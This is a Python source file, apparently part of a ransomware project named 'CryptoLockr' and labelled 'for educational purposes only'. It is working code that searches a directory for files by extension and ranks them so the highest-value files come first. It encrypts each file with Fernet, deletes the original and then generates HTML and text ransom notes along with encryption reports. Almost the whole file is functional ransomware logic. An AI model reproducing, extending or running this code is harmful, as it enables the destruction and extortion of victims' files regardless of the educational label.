"""
CryptoLockr Encryption Module

This module handles file encryption using Fernet symmetric encryption.
For educational purposes only.
"""

import os
from pathlib import Path
from typing import List, Tuple
from cryptography.fernet import Fernet
from ransom_note import RansomNoteGenerator
from statistics import EncryptionStatistics
from file_priority import FilePrioritizer


class FileEncryptor:
    """Handles file encryption operations."""
    
    def __init__(self):
        """Initialize the FileEncryptor with a new encryption key."""
        self.key = Fernet.generate_key()
        self.cipher = Fernet(self.key)
    
    def save_key(self, key_file: str = "encryption_key.key") -> None:
        """
        Save the encryption key to a file.
        
        Args:
            key_file: Path to save the encryption key
        """
        with open(key_file, 'wb') as f:
            f.write(self.key)
        print(f"[+] Encryption key saved to: {key_file}")
        print(f"[!] KEEP THIS KEY SAFE - You will need it to decrypt files!")
    
    def find_target_files(self, extensions: List[str], directory: str = ".") -> List[Path]:
        """
        Find all files with specified extensions in the directory.
        
        Args:
            extensions: List of file extensions to target (without dots)
            directory: Directory to search (default: current directory)
            
        Returns:
            List of Path objects for matching files
        """
        target_files = []
        dir_path = Path(directory)
        
        for ext in extensions:
            # Ensure extension doesn't have a leading dot
            ext = ext.lstrip('.')
            # Find all files with this extension
            target_files.extend(dir_path.glob(f"*.{ext}"))
        
        # Filter out already encrypted files
        target_files = [f for f in target_files if not f.suffix == '.locked']
        
        return sorted(target_files)
    
    def encrypt_file(self, file_path: Path) -> Tuple[bool, str]:
        """
        Encrypt a single file.
        
        Args:
            file_path: Path to the file to encrypt
            
        Returns:
            Tuple of (success: bool, message: str)
        """
        try:
            # Read the original file
            with open(file_path, 'rb') as f:
                file_data = f.read()
            
            # Encrypt the data
            encrypted_data = self.cipher.encrypt(file_data)
            
            # Write encrypted data to new file with .locked extension
            encrypted_path = file_path.with_suffix(file_path.suffix + '.locked')
            with open(encrypted_path, 'wb') as f:
                f.write(encrypted_data)
            
            # Remove the original file
            os.remove(file_path)
            
            return True, f"Encrypted: {file_path.name} -> {encrypted_path.name}"
        
        except Exception as e:
            return False, f"Failed to encrypt {file_path.name}: {str(e)}"
    
    def encrypt_files(self, extensions: List[str], directory: str = ".", dry_run: bool = False, generate_ransom_note: bool = True, use_prioritization: bool = True, generate_report: bool = True) -> dict:
        """
        Encrypt all files with specified extensions in the directory.
        
        Args:
            extensions: List of file extensions to target
            directory: Directory to search
            dry_run: If True, only simulate the operation
            generate_ransom_note: If True, generate ransom notes after encryption
            use_prioritization: If True, sort files by priority
            generate_report: If True, generate encryption statistics report
            
        Returns:
            Dictionary with operation statistics
        """
        target_files = self.find_target_files(extensions, directory)
        
        results = {
            'total': len(target_files),
            'successful': 0,
            'failed': 0,
            'messages': [],
            'encrypted_files': []
        }
        
        if len(target_files) == 0:
            results['messages'].append(f"[!] No files found with extensions: {', '.join(extensions)}")
            return results
        
        # Initialize statistics and prioritization
        stats = EncryptionStatistics() if generate_report else None
        prioritizer = FilePrioritizer() if use_prioritization else None
        
        # Show prioritization analysis
        if prioritizer and not dry_run:
            prioritizer.print_priority_summary(target_files)
            target_files = prioritizer.sort_by_priority(target_files)
            print(f"\n[*] Files will be encrypted in priority order (highest value first)")
        
        print(f"\n[*] Found {len(target_files)} file(s) to encrypt")
        
        if dry_run:
            print("[*] DRY RUN MODE - No files will be encrypted")
            for file_path in target_files:
                print(f"    Would encrypt: {file_path.name}")
                results['messages'].append(f"Would encrypt: {file_path.name}")
            return results
        
        # Actual encryption
        for file_path in target_files:
            # Track statistics before encryption
            if stats:
                stats.add_file(file_path, success=True)
            
            success, message = self.encrypt_file(file_path)
            results['messages'].append(message)
            print(f"    {message}")
            
            if success:
                results['successful'] += 1
                results['encrypted_files'].append(file_path.with_suffix(file_path.suffix + '.locked').name)
            else:
                results['failed'] += 1
                if stats:
                    stats.failed_count += 1
                    stats.successful_count -= 1
        
        # Finalize statistics
        if stats:
            stats.finalize()
            stats.print_summary()
        
        # Generate ransom notes if any files were encrypted
        if generate_ransom_note and results['successful'] > 0:
            print(f"\n[*] Generating ransom notes...")
            note_generator = RansomNoteGenerator()
            note_paths = note_generator.generate_all_notes(results['encrypted_files'], directory)
            
            print(f"[+] Ransom notes created:")
            print(f"    HTML: {note_paths['html']}")
            print(f"    TXT:  {note_paths['txt']}")
            results['ransom_notes'] = note_paths
        
        # Generate detailed report
        if generate_report and stats and results['successful'] > 0:
            report_path = os.path.join(directory, "encryption_report.txt")
            stats.save_report(report_path, format="text")
            
            json_report_path = os.path.join(directory, "encryption_report.json")
            stats.save_report(json_report_path, format="json")
        
        return results
